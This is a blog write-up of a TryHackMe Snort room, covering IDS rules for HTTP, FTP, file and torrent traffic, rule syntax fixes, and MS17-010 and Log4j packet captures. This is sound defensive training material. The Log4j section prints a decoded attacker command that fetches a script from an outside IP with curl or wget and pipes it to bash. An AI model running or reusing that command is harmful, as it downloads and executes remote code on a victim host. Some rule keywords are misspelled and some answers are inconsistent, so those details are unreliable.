---
title: "Snort Challenge — The Basics Write-up"
date: "2024-07-29"
tags:
  - "Snort"
  - "TryHackMe"
  - "CTF"
  - "IDS"
  - "Network Security"
note: "TryHackMe Snort room write-up: HTTP, FTP, PNG, torrent, syntax troubleshooting, MS17-010, and Log4j rules."
dir: auto
---

Hi folks, I'm Ahmed Hamdy (zeus). This is almost my first write-up, and I hope you all find it helpful!

> Level -&gt; Easy

You should complete the [Snort](https://tryhackme.com/room/snort) room to be familiar with this topic. Enjoy!

## Writing IDS Rules (HTTP)

#### Write a **single** rule to detect "**all TCP port 80 traffic**" packets in the given pcap file. What is the number of detected packets?

I'll navigate to the pcap path using this command:
```shell
cd ~/Desktop/Exercise-Files/TASK-2\ \(HTTP\)/
```
We’ll find two files: **local.rule**, which we use to create our first detection rule, and **mx-3.pcap**, which we run our rule on. After executing the `nano local.rules` command, I'll use this rule:
 ```yaml
 alert tcp any any <> any 80 (msg:"TCP port 80 Detected"; sid:1000001; rev:1;)
```
This rule means it will detect any source and destination IP in any direction (&lt;&gt;) for any source port that uses destination port 80.

Then, I ran this command to execute my rule:
```shell
sudo snort -c local.rules -A full -l . -r mx-3.pcap 
```
- `-c` refers to defining the config file
- `-A` specifies the alert mode. I chose Full alert mode to provide all possible information about the alert
- `-l` sets the logger mode
- `-r` reads the pcap file

The full alert mode creates an output file in the same directory called `snort.log.1722165890`.

I run this command to read the output
```shell
sudo snort -r snort.log.1722165890
```

The result is **164** packets detected.

#### 2. Investigate the log file. What is the destination address of packet 63?

To find this answer, I used the following command:
```shell
sudo snort -r snort.log.1722165890 -n 63
```

Answer: 216.239.59.99
#### 3. What is the ACK number of packet 64?

For this, I examined the second packet from the bottom in the log file to find the ACK number and obtained its value.

Answer: **0x2E6B5384**
#### 4. What is the SEQ number of packet 62?

Similarly, I examined the 62nd packet from the bottom in the log file to find the SEQ number and recorded its value.

Answer: **0x36C21E28**
#### 5. What is the TTL of packet 65?

Again, following the same approach as for the previous questions, I examined the 65th packet from the bottom in the log file to find the TTL value.

Answer-5: **128** | Answer-6: **145.254.160.237** | Answer-7: **3372**

## Writing IDS Rules (FTP)

#### 1. Write a **single** rule to detect "**all TCP port 21**" traffic in the given pcap file. What is the number of detected packets?

I'll navigate to the `Task-3` directory and use the `nano` command to write a rule in the `local.rules` file.
```yaml
alert tcp any any <> any 21 (msg:"FTP Traffic Detected"; sid:1000001; rev:1;)
```
ran the rule on the `ftp-png-gif.pcap` file with the same command:
```shell
sudo snort -c local.rules -A full -l . -r ftp-png-gif.pcap
```

The result is **307** packets detected.

#### 2. What is the FTP service name?

To find the FTP service name, I converted the log file to a string to better understand the output:
```shell
sudo strings snort.log.1722168030 > ext.txt
```
Then, I used the `grep` command to search for the FTP service name:
```shell
cat ext.txt | grep -i "ftp"
```

Answer: **Microsoft FTP Service**
#### 3. Write a rule to detect failed FTP login attempts in the given pcap. What is the number of detected packets?

The hint provides a failed login status code `530 User`, so I used the `content` tag in my rule to match this:
```yaml
alert tcp any 21 <> any any (msg:"FTP Login Failed"; content:"530 User"; sid:100002; rev:1;)
```
Remember to remove the old log and alert files before running the new rule:
```shell
sudo rm snort.log.*
```
Answer: **41**
#### 4.Write a rule to detect successful FTP logins in the given pcap. What is the number of detected packets?
I didn’t write a new rule for this. Instead, I used the `ext.txt` file from the previous step and searched for login success with the `230` status code:
```yaml
cat ext.txt | grep -i "230"
```

Answer: **1**
#### 5. Write a rule to detect FTP login attempts with a valid username but no password entered yet. What is the number of detected packets?

To detect this, we need to know the status code for when a password hasn’t been entered. From the hint, we find that the relevant status code is `331 Password`. I used the following rule to match this:
```yaml
alert tcp any 21 <> any any (msg:"FTP Password incorrect"; content:"331 Password"; sid:1000003; rev:1;)
```
Answer: **42**
#### 6. #### Write a rule to detect FTP login attempts with the "Administrator" username but no password entered yet. What is the number of detected packets?

For this, I used the `content` tag multiple times to match both `"Password"` and `"Administrator"`:
```yaml
alert tcp any 21 <> any any (msg:"Password not entered yet"; content:"Passowrd"; content:"Requrie"; content:"Administrator"; sid:1000004; rev:1;)
```

Alternatively, you can use the `ext.txt` file and grep for the relevant keywords:
```yaml
cat ext.txt | grep -e "Password" -e "require"
```

Answer: **7**
## Writing IDS Rules (PNG)

#### 1. Write a rule to detect the PNG file in the given pcap. Investigate the logs and identify the software name embedded in the packet.

Navigate to the task path and open the `local.rules` file to add the following rule:
```yaml
alert tcp any 80 <> any any (msg:"File NOT Allowed"; content:"PNG"; sid:1000002; rev:1;)
```
After running the rule, convert the log file to a string to identify the software name embedded in the packet:
```shell
sudo strings file.log
```

Answer: **Adobe ImageReady**

#### 2. Write a rule to detect the GIF file in the given pcap. Investigate the logs and identify the image format embedded in the packet.

To detect GIF files, use the magic number `|47 49 46 38 39 61|` which corresponds to the file signature for GIF files:
```yaml
alert tcp any 80 <> any any (msg:"File NOT Allowed"; content:"|47 49 46 38 39 61|"; sid:1000002; rev:4;)
```

After running the rule, you need to read the log file to get the full packet details in HEX format. Use the following command:
```yaml
sudo snort -r file.log -X
```

Answer: **GIF89a**
## Writing IDS Rules (Torrent Metafile)
#### 1. Write a rule to detect the torrent metafile in the given pcap. What is the number of detected packets?

To detect torrent metafiles, we need to match any request or response related to `.torrent` files. Use the following rule:
```yaml
alert tcp any any <> any any (msg:"Torrent Traffic Detected"; content:".torrent"; sid:100001; rev:1;)
```
This rule will trigger an alert for any TCP traffic containing `.torrent`.
Answer: **2**
#### What is the name of the torrent application?

To determine the name of the torrent application, convert the log file to a string format as previously done:
```shell
sudo strings file.log > ext.txt
```
This will help you identify the application name embedded in the packet.

Answer: **bittorrent**
#### What is the hostname of the torrent metafile?

As shown in the screenshot, the hostname of the torrent metafile is: **tracker2.torrentbox.com**.
## Troubleshooting Rule Syntax Errors

#### 1. Fix the syntax error in the `local-1.rules` file and make it work smoothly. What is the number of detected packets?

The original rule contains a syntax error. The correct format should use a colon (`:`) instead of a semicolon (`;`). Here’s the corrected rule:
```yaml
alert tcp any 3372 -> any any (msg:"Troubleshooting 1"; sid:1000001; rev:1;)
```
After fixing the rule, the number of detected packets is **16**.
#### 2. Fix the syntax error in `local-2.rules` file and make it work smoothly. What is the number of detected packets?

The original rule missed specifying the source IP, which should be `any`. The corrected rule is:
```yaml
alert icmp any -> any any (msg:"Troubleshooting 2"; sid:1000001; rev:1;)
```
The number of detected packets is **68**.
#### 3. Fix the syntax error in `local-3.rules` file and make it work smoothly. What is the number of detected packets?

In this case, the `sid` number should be unique for each rule. The corrected rules are:
```yaml
alert icmp any any -> any any (msg:"ICMP Packet Found"; sid:1000001; rev:1;)
alert tcp any any -> any 80,443 (msg:"HTTPX Packet Found"; sid:1000002; rev:1;)
```
The number of detected packets is **87**.
#### 4. Fix the syntax error in `local-4.rules` file and make it work smoothly. What is the number of detected packets?

In this case, there is a colon (`:`) instead of a semicolon (`;`). The corrected rules are:
```yaml
alert icmp any any -> any any (msg:"ICMP Packet Found"; sid:1000001; rev:1;)
alert tcp any 80,443 -> any any (msg:"HTTPX Packet Found"; sid:1000002; rev:1;)
```
The number of detected packets is **90**.
#### 5. Fix the syntax error in `local-5.rules` file and make it work smoothly. What is the number of detected packets?

The second rule has an incorrect direction (`<-`) and the last rule has a colon (`:`) instead of a semicolon (`;`). The corrected rules are:
```yaml
alert icmp any any -> any any (msg:"ICMP Packet Found"; sid:1000001; rev:1;)
alert icmp any any -> any any (msg:"Inbound ICMP Packet Found"; sid:1000002; rev:1;)
alert tcp any any -> any 80,443 (msg:"HTTPX Packet Found"; sid:1000003; rev:1;)
```
The number of detected packets is **155**.
#### 6. Fix the logical error in `local-6.rules` file and make it work smoothly to create alerts. What is the number of detected packets?

The rule has three errors: a space in the `msg:` field, the content should be case-insensitive, and a space gap in the `sid:` field. The corrected rule is:
```yaml
alert tcp any any <> any 80 (msg:"GET Request Found"; content:"|67 65 74|"; nocase; sid:100001; rev:1;)
```
The number of detected packets is **2**.
#### 7. Fix the logical error in `local-7.rules` file and make it work smoothly to create alerts. What is the name of the required option?
The rule has a couple of issues: it is missing the `msg:` field and has a space in the `sid:` field. To determine the correct message, use [CyberChef](https://cyberchef.org) to decode the hex value.

1. Go to [CyberChef](https://cyberchef.org).
2. Drag and drop "From Hex" into the Recipe section on the left.
3. Type the hex value into the Input field on the right.
4. The Output field will show the converted text.
For this example, the converted text reveals that we are looking for "HTML files," so the `msg:` field should be “HTML file found.”

Additionally, remove the space in the `sid:` field.

The required option is `msg:`.

## Using External Rules (MS17-010)

#### 1. Use the given rule file (`local.rules`) to investigate the MS17-010 exploitation. What is the number of detected packets?

Run the `local.rules` file as usual with the following command:
```shell
sudo snort -c local.rules -A full -l . -r ms-17-010.pcap
```
This will analyze the `ms-17-010.pcap` file and provide the number of detected packets.

Answer: **25154**
#### 2. Use `local-1.rules` (an empty file) to write a new rule to detect payloads containing the `"\IPC$"` keyword. What is the number of detected packets?

Write the following rule to detect payloads containing the `\IPC$` keyword:
```yaml
alert tcp any any <> any any (msg:"Payload Detected"; content:"\\IPC$"; sid:1000001; rev:1;)
```
In this rule, the double backslashes (`\\`) are used to escape the backslash character. The number of detected packets is **12**.
#### 3. What is the requested path?

To determine the requested path, use the following command to extract and search the log file:
```yaml
sudo strings file.log | grep -i "\\IPC$"
```
This command will search for the `\IPC$` keyword in the log file and show the requested path.

Answer: **\\192.168.116.138\IPC$**
#### 4. What is the CVSS v2 score of the MS17-010 vulnerability?

A simple Google search reveals that the CVSS v2 score for the MS17-010 vulnerability is **9.3**.
## Using External Rules (Log4j)

#### 1. Use the given rule file (`local.rules`) to investigate the Log4j exploitation. What is the number of detected packets?

Run the `local.rules` file with the following command to analyze the `log4j.pcap` file:
```shell
sudo snort -c local.rules -r log4j.pcap -A full -l .
```

Answer: **26**
#### 2. How many rules were triggered?

Answer: **4**
#### 3. What are the first six digits of the triggered rule SIDs?

To find the first six digits of the triggered rule SIDs, use the following command:\
```shell
sudo strings file.log | grep -i -e "sid"
```
This will output the SIDs from the log file. Extract the first six digits of the triggered rule SIDs from the results. The answer is **210037**.
#### 4. Use `local-1.rules` (an empty file) to write a new rule to detect packet payloads **between 770 and 855 bytes**. What is the number of detected packets?

Write the following rule to detect packet payloads within the specified size range:
```yaml
alert tcp any any -> any any (msg: "Packet payload size between 770 and 855 bytes detected"; dsize: 770<>855; sid: 1000001;)
```

The `dsize` option filters packet payload sizes. After running Snort with this rule, you would get **42** packets detected.

Answer: **41**
#### 5. What is the name of the used encoding algorithm?

To determine the encoding algorithm used, you can check the payloads of the packets or search the log file for specific encoding methods. Use the following commands to search for `base64` or other encoding algorithms in the log file:
```shell
sudo snort -r file.log | grep -i "base64"
```
OR
```shell
sudo strings file.log | grep -i "base64"
```

as you see found base64 encoding
Answer: **base64**
#### 6. What is the IP ID of the corresponding packet?

To find the IP ID, use the following command to search for the IP address and the string "ID" in the alert file:
```shell
sudo strings alert | grep -e 45.155.205.233 -e ID
```
Based on the search, the IP ID of the corresponding packet is **62808**.

Answer: **62808**
#### 7. Decode the encoded command. What is the attacker’s command?

To decode the encoded command, use CyberChef:

1. Go to [CyberChef](https://cyberchef.org).
2. Select the “From Base64” option.
3. Paste the encoded command and decode it.

The decoded attacker’s command is:
```shell
(curl -s 45.155.205.233:5874/162.0.228.253:80||wget -q -O- 45.155.205.233:5874/162.0.228.253:80)|bash
```

#### 8. What is the CVSS v2 score of the Log4j vulnerability?

A simple Google search reveals that the CVSS v2 score for the Log4j vulnerability is **9.3**.

---
It was a really helpful room for getting more familiar with Snort. After finishing the intro room, I wanted more practice where we can create more rules, The detailed exercises provided valuable hands-on experience. Thanks for reading, and I hope you find this write-up useful!
